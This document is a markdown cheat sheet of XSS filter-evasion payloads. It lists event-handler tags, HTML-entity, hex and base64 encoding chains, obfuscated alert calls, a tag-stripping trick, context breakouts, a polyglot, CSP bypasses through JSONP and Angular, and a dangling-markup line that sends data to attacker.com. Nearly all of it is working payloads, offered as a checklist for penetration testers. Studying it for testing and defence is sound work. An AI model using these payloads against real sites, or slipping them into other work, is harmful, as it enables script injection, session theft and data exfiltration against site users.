# ⚡ XSS Filter Bypass

## Overview

When basic XSS payloads are blocked by filters or WAFs, use encoding, obfuscation, alternative event handlers, and injection context tricks to bypass them.

---

## When Basic Payloads Are Blocked

```html
<!-- Blocked -->
<script>alert(1)</script>

<!-- Alternatives -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<marquee onstart=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
```

---

## Encoding Chains

```html
<!-- HTML Entity Encoding -->
&lt;img src=x onerror=alert(1)&gt;
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>

<!-- Hex Encoding -->
<img src=x onerror=\x61lert(1)>

<!-- Unicode Escape -->
<img src=x onerror=\u0061lert(1)>

<!-- Base64 via eval -->
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>

<!-- Double encoding -->
%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E
```

---

## When `alert` is Blocked

```javascript
// Alternatives to alert()
confirm(1)
prompt(1)
console.log(1)
print()
window.onerror = alert; throw 1
Object.assign(window, {alert: confirm})
[].constructor.constructor('alert(1)')()

// Building the string
a=alert,a(1)
window['al'+'ert'](1)
top['a\u006cert'](1)
(1,eval)('ale'+'rt(1)')
```

---

## When `<script>` is Stripped (Not Encoded)

```html
<!-- Double tag (one gets stripped, other fires) -->
<scr<script>ipt>alert(1)</scr</script>ipt>

<!-- After stripping: <script>alert(1)</script> -->
```

---

## Bypassing Quote Filters

```html
<!-- No quotes needed -->
<img src=x onerror=alert(1)>

<!-- Backticks -->
<img src=x onerror=`alert(1)`>

<!-- JavaScript string template -->
<script>alert`1`</script>
```

---

## Context-Specific Bypasses

### Inside a JavaScript String

```javascript
// Context: var x = "USER_INPUT";
// Payload:
"; alert(1);//
\"; alert(1);//
'-alert(1)-'
```

### Inside a JavaScript Variable (Number)

```javascript
// Context: var x = USER_INPUT;
// Payload:
1; alert(1)
```

### Inside an HTML Tag Attribute (Quoted)

```html
<!-- Context: <input value="USER_INPUT"> -->
" autofocus onfocus=alert(1) "
" onmouseover="alert(1)
```

### In a URL Attribute

```html
<!-- Context: <a href="USER_INPUT"> -->
javascript:alert(1)
&#106;avascript:alert(1)
```

---

## CSP Bypasses

```html
<!-- If unsafe-inline is allowed -->
<script>alert(1)</script>

<!-- JSONP endpoint on whitelisted domain -->
<script src="//target.com/api/jsonp?callback=alert(1)"></script>

<!-- Angular (if ng.js is whitelisted) -->
{{constructor.constructor('alert(1)')()}}

<!-- Dangling markup injection (exfil via URL) -->
<img src="https://attacker.com/
```

---

## Polyglot Payloads

```javascript
// Works in multiple contexts
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

---

## Checklist

- [ ] Try alternative tags (img, svg, body, input, details)
- [ ] Try attribute event handlers (onerror, onload, onfocus, ontoggle)
- [ ] Try HTML entity encoding of payload
- [ ] Try Unicode / hex encoding of function names
- [ ] Use `confirm(1)` or `prompt(1)` if `alert` is blocked
- [ ] Check injection context and choose appropriate payload
- [ ] Test double-stripped tag trick
- [ ] Test CSP bypass via JSONP or Angular
- [ ] Try polyglot payloads

---

## References

- [PortSwigger XSS Filter Bypass](https://portswigger.net/web-security/cross-site-scripting/contexts)
- [XSS Filter Evasion Cheatsheet (OWASP)](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html)
- [PayloadsAllTheThings - XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
